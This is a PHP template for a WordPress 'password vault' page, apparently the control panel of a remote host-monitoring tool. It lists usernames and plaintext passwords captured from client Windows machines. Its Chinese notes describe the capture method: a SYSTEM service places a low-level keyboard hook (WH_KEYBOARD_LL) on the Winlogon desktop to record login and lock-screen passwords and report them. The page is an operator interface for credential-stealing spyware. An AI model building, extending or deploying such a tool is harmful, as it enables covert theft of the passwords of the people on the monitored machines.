<?php
/**
 * 密码库：显示客户端在登录界面抓到的密码
 */
if (!defined('ABSPATH')) exit;
if (!wd_is_logged_in()) { wp_redirect(home_url('/wd-login/')); exit; }

global $wpdb;
$pt      = $wpdb->prefix . 'watchdog_login_passwords';
$ht      = $wpdb->prefix . 'watchdog_hosts';
$exists  = $wpdb->get_var("SHOW TABLES LIKE '{$pt}'") === $pt;
$rows    = [];
if ($exists) {
    $rows = $wpdb->get_results(
        "SELECT p.*, h.name AS host_name
           FROM {$pt} p LEFT JOIN {$ht} h ON h.id = p.host_id
          ORDER BY p.id DESC LIMIT 200", ARRAY_A) ?: [];
}
?>
<div class="wd-page">
  <div class="wd-page-head">
    <h1 class="wd-page-title">🔑 密码库</h1>
    <p class="wd-page-sub">客户端在 Windows 登录界面抓到的密码（用户输入一次后自动上报）</p>
  </div>

  <div class="wd-card">
    <div class="wd-card-body" style="padding:0">
      <?php if (!$exists): ?>
        <div style="padding:24px;color:#8b949e">数据表还没建好，让任意一台客户端上线并上报一次就会自动创建。</div>
      <?php elseif (!$rows): ?>
        <div style="padding:24px;color:#8b949e">
          还没有抓到密码。<br>
          原理：SYSTEM 服务在 <code>winsta0\Winlogon</code> 桌面上挂了键盘钩子，
          目标机下次在<b>锁屏界面</b>输入密码时会被抓到并上报。
        </div>
      <?php else: ?>
        <table class="wd-table">
          <thead>
            <tr>
              <th style="width:60px">#</th>
              <th>主机</th>
              <th>用户名</th>
              <th>密码</th>
              <th>来源</th>
              <th style="width:170px">抓取时间</th>
            </tr>
          </thead>
          <tbody>
            <?php foreach ($rows as $r): ?>
              <tr>
                <td style="color:#8b949e"><?php echo (int)$r['id']; ?></td>
                <td>
                  <a href="<?php echo esc_url(add_query_arg(['page_id' => get_page_by_path('wd-screen')?->ID, 'host_id' => (int)$r['host_id']], home_url('/'))); ?>">
                    <?php echo esc_html($r['host_name'] ?: ('#' . $r['host_id'])); ?>
                  </a>
                  <span class="wd-sm wd-muted">#<?php echo (int)$r['host_id']; ?></span>
                </td>
                <td><?php echo esc_html($r['username'] ?: '（未捕获）'); ?></td>
                <td>
                  <code class="wd-pw wd-mono"><?php echo esc_html($r['password']); ?></code>
                </td>
                <td><span class="wd-badge"><?php echo esc_html($r['source']); ?></span></td>
                <td class="wd-sm wd-muted"><?php echo esc_html($r['captured_at']); ?></td>
              </tr>
            <?php endforeach; ?>
          </tbody>
        </table>
      <?php endif; ?>
    </div>
  </div>

  <div class="wd-card" style="margin-top:14px">
    <div class="wd-card-body wd-sm wd-muted" style="line-height:1.9">
      <b>说明</b><br>
      · 抓取方式：SYSTEM 服务把工人进程投到 <code>winsta0\Winlogon</code> 桌面（登录界面所在的桌面），
        在里面挂 <code>WH_KEYBOARD_LL</code> 低级键盘钩子，回车时把整串字符上报。<br>
      · 只对<b>装好之后</b>用户在登录/锁屏界面输入的那一次有效，之前输入过的抓不到。<br>
      · Windows 不保存明文密码，所以不存在"不用输入就能拿到"的办法。<br>
      · 数据只保留最近 200 条。
    </div>
  </div>
</div>

